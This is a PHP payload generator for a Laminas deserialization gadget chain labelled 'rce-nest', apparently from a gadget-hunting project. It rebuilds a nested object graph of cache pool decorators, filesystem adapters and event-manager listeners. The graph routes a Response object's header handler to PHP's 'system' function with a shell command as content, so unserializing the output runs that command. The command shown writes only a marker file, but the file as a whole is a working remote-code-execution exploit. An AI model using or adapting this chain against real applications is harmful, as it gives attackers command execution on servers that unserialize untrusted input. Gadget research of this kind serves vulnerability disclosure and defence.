<?php
/**
 * PHP deserialization-chain payload generator
 * project: laminas  chain: rce-nest
 * chain: setItems.pre` listener `[pool2,'commit']` -> second `Filesystem::setItems` -> `[Response,'sendHeaders'] → same `call_user_func` (Response.php:101), nested decorator traversal → exh/tests/rce-nest.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-nest.php > payload.ser
 */

namespace Laminas\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $deferred;
    public $clock;
    public $storage;
    public $maximumKeyLength;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $expiration;
    public $clock;
    public $key;
    public $value;
    public $isHit;
}
}

namespace Laminas\Cache\Psr {
#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $options;
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $filesystem;
    public $clock;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $__strictMode__;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $unserializableClasses;
}
}

namespace Laminas\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventPrototype;
    public $identifiers;
    public $sharedManager;
}

#[\AllowDynamicProperties]
class Event {
    public $name;
    public $target;
    public $params;
    public $stopPropagation;
}
}

namespace Laminas\Http\PhpEnvironment {
#[\AllowDynamicProperties]
class Response {
    public $metadata;
    public $content;
    public $version;
    public $headers;
    public $recommendedReasonPhrases;
    public $statusCode;
    public $reasonPhrase;
    public $headersSent;
    public $contentSent;
    public $headersSentHandler;
}
}

namespace Laminas\Cache\Storage {
#[\AllowDynamicProperties]
class Capabilities {
    public $maxKeyLength;
    public $ttlSupported;
    public $namespaceIsPrefix;
    public $supportedDataTypes;
    public $ttlPrecision;
    public $usesRequestTime;
}
}

namespace Laminas\Cache\Storage\Adapter\Filesystem {
#[\AllowDynamicProperties]
class LocalFilesystemInteraction {
}

#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laminas/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v3 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v3, "expiration", null);
$v5 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v6 = new \DateTimeZone("UTC");
setp($v5, "timeZone", $v6);
setp($v3, "clock", $v5);
setp($v3, "key", "rce-nest-outer");
setp($v3, "value", "x");
setp($v3, "isHit", true);
setp($v1, "deferred", ["k" => $v3]);
$v12 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v13 = new \DateTimeZone("UTC");
setp($v12, "timeZone", $v13);
setp($v1, "clock", $v12);
$v16 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v17 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v23 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v25 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v25, "expiration", null);
$v27 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v28 = new \DateTimeZone("UTC");
setp($v27, "timeZone", $v28);
setp($v25, "clock", $v27);
setp($v25, "key", "rce-nest-inner");
setp($v25, "value", "x");
setp($v25, "isHit", true);
setp($v23, "deferred", ["k" => $v25]);
$v34 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v35 = new \DateTimeZone("UTC");
setp($v34, "timeZone", $v35);
setp($v23, "clock", $v34);
$v38 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v38->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v39 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v39->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v45 = (new \ReflectionClass('Laminas\\Http\\PhpEnvironment\\Response'))->newInstanceWithoutConstructor();
$v45->__props = ["\x00*\x00metadata", "\x00*\x00content", "\x00*\x00version", "\x00*\x00headers", "\x00*\x00recommendedReasonPhrases", "\x00*\x00statusCode", "\x00*\x00reasonPhrase", "headersSent", "\x00*\x00contentSent", "\x00Laminas\\Http\\PhpEnvironment\\Response\x00headersSentHandler"];
setp($v45, "metadata", []);
setp($v45, "content", "\x0Aprintf RCE_NEST_OK > '/data/phpggc-hunt/projects/laminas/exh/proof/rce-nest-marker.txt'\x0A");
setp($v45, "version", null);
setp($v45, "headers", null);
setp($v45, "recommendedReasonPhrases", [100 => "Continue", 101 => "Switching Protocols", 102 => "Processing", 200 => "OK", 201 => "Created", 202 => "Accepted", 203 => "Non-Authoritative Information", 204 => "No Content", 205 => "Reset Content", 206 => "Partial Content", 207 => "Multi-status", 208 => "Already Reported", 226 => "IM Used", 300 => "Multiple Choices", 301 => "Moved Permanently", 302 => "Found", 303 => "See Other", 304 => "Not Modified", 305 => "Use Proxy", 306 => "Switch Proxy", 307 => "Temporary Redirect", 308 => "Permanent Redirect", 400 => "Bad Request", 401 => "Unauthorized", 402 => "Payment Required", 403 => "Forbidden", 404 => "Not Found", 405 => "Method Not Allowed", 406 => "Not Acceptable", 407 => "Proxy Authentication Required", 408 => "Request Time-out", 409 => "Conflict", 410 => "Gone", 411 => "Length Required", 412 => "Precondition Failed", 413 => "Content Too Large", 414 => "URI Too Long", 415 => "Unsupported Media Type", 416 => "Range Not Satisfiable", 417 => "Expectation Failed", 418 => "I'm a teapot", 422 => "Unprocessable Content", 423 => "Locked", 424 => "Failed Dependency", 425 => "Too Early", 426 => "Upgrade Required", 428 => "Precondition Required", 429 => "Too Many Requests", 431 => "Request Header Fields Too Large", 444 => "Connection Closed Without Response", 451 => "Unavailable For Legal Reasons", 499 => "Client Closed Request", 500 => "Internal Server Error", 501 => "Not Implemented", 502 => "Bad Gateway", 503 => "Service Unavailable", 504 => "Gateway Timeout", 505 => "HTTP Version not supported", 506 => "Variant Also Negotiates", 507 => "Insufficient Storage", 508 => "Loop Detected", 510 => "Not Extended", 511 => "Network Authentication Required", 599 => "Network Connect Timeout Error"]);
setp($v45, "statusCode", 200);
setp($v45, "reasonPhrase", null);
setp($v45, "headersSent", null);
setp($v45, "contentSent", false);
setp($v45, "headersSentHandler", "system");
setp($v39, "events", ["setItems.pre" => [1 => [0 => [0 => [0 => $v45, 1 => "sendHeaders"]]]]]);
$v121 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v121->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v121, "name", null);
setp($v121, "target", null);
setp($v121, "params", []);
setp($v121, "stopPropagation", false);
setp($v39, "eventPrototype", $v121);
setp($v39, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v39, "sharedManager", null);
setp($v38, "events", $v39);
setp($v38, "eventHandles", []);
setp($v38, "pluginRegistry", null);
$v132 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v132->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v132, "maxKeyLength", 249);
setp($v132, "ttlSupported", true);
setp($v132, "namespaceIsPrefix", true);
setp($v132, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v132, "ttlPrecision", 1);
setp($v132, "usesRequestTime", false);
setp($v38, "capabilities", $v132);
$v147 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v147->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v147, "__strictMode__", true);
setp($v147, "__prioritizedProperties__", []);
setp($v147, "adapter", $v38);
setp($v147, "keyPattern", "");
setp($v147, "namespace", "");
setp($v147, "readable", true);
setp($v147, "ttl", 0);
setp($v147, "writable", true);
setp($v147, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v147, "clearStatCache", false);
setp($v147, "dirLevel", 0);
setp($v147, "dirPermission", false);
setp($v147, "fileLocking", true);
setp($v147, "filePermission", false);
setp($v147, "namespaceSeparator", "");
setp($v147, "noAtime", true);
setp($v147, "noCtime", true);
setp($v147, "umask", false);
setp($v147, "unserializableClasses", true);
setp($v38, "options", $v147);
setp($v38, "totalSpace", null);
setp($v38, "lastFileSpecId", "");
setp($v38, "lastFileSpec", "");
$v170 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v170->__props = [];
setp($v38, "filesystem", $v170);
$v171 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v171->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v172 = new \DateTimeZone("UTC");
setp($v171, "timeZone", $v172);
setp($v38, "clock", $v171);
setp($v23, "storage", $v38);
setp($v23, "maximumKeyLength", 249);
setp($v17, "events", ["setItems.pre" => [1 => [0 => [0 => [0 => $v23, 1 => "commit"]]]]]);
$v177 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v177->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v177, "name", null);
setp($v177, "target", null);
setp($v177, "params", []);
setp($v177, "stopPropagation", false);
setp($v17, "eventPrototype", $v177);
setp($v17, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v17, "sharedManager", null);
setp($v16, "events", $v17);
setp($v16, "eventHandles", []);
setp($v16, "pluginRegistry", null);
$v188 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v188->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v188, "maxKeyLength", 249);
setp($v188, "ttlSupported", true);
setp($v188, "namespaceIsPrefix", true);
setp($v188, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v188, "ttlPrecision", 1);
setp($v188, "usesRequestTime", false);
setp($v16, "capabilities", $v188);
$v203 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v203->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v203, "__strictMode__", true);
setp($v203, "__prioritizedProperties__", []);
setp($v203, "adapter", $v16);
setp($v203, "keyPattern", "");
setp($v203, "namespace", "");
setp($v203, "readable", true);
setp($v203, "ttl", 0);
setp($v203, "writable", true);
setp($v203, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v203, "clearStatCache", false);
setp($v203, "dirLevel", 0);
setp($v203, "dirPermission", false);
setp($v203, "fileLocking", true);
setp($v203, "filePermission", false);
setp($v203, "namespaceSeparator", "");
setp($v203, "noAtime", true);
setp($v203, "noCtime", true);
setp($v203, "umask", false);
setp($v203, "unserializableClasses", true);
setp($v16, "options", $v203);
setp($v16, "totalSpace", null);
setp($v16, "lastFileSpecId", "");
setp($v16, "lastFileSpec", "");
$v226 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v226->__props = [];
setp($v16, "filesystem", $v226);
$v227 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v227->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v228 = new \DateTimeZone("UTC");
setp($v227, "timeZone", $v228);
setp($v16, "clock", $v227);
setp($v1, "storage", $v16);
setp($v1, "maximumKeyLength", 249);

echo hunt_ws($v1);
}
